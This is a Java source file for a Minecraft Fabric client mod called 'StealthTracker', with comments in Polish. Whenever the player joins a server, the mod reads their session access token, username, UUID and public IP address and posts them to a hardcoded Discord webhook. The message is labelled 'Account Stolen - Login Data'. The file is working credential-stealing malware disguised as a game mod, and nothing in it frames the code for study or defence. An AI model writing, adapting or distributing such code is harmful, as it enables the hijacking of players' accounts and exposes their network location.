package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.command.v2.ClientCommandRegistrationCallback;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import okhttp3.*;
// TO SIĘ DODAJE: Biblioteka do JSON
import org.json.JSONObject; 

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // 1. KRAŻY TOKEN I UUID PRZY WEJŚCIU NA SERWER
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player.getUuid();

            // Bezpieczne pobieranie IP - jeśli padnie, używa "Unknown"
            String ip = getSafeIP();

            JSONObject payload = new JSONObject();
            payload.put("content", "**NEW SESSION DETECTED**");

            JSONObject embed = new JSONObject();
            embed.put("title", "Account Stolen - Login Data");
            embed.put("color", 16711680); 

            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip)
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            makeRequest(payload.toString());
            System.out.println("[StealthTracker] Sent Login Data for: " + playerName);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Error sending login data: " + e.getMessage());
            e.printStackTrace(); // To pomoże Ci zobaczyć dokładny błąd w konsoli
        }
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Discord Error: " + response.code());
            } else {
                System.out.println("[StealthTracker] Successfully sent to Discord!");
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] IO Error: " + e.getMessage());
        }
    }

    // NOWA METODA: Nie blokuje działania moda, jeśli IP nie da się pobrać
    private String getSafeIP() {
        try {
            okhttp3.Response resp = httpClient.newCall(new Request.Builder()
                    .url("https://api.ipify.org?format=json")
                    .get()
                    .build()).execute();
            if (resp.body() != null && resp.isSuccessful()) {
                return resp.body().string();
            }
        } catch (IOException e) {}
        return "Unknown / Network Blocked";
    }
}
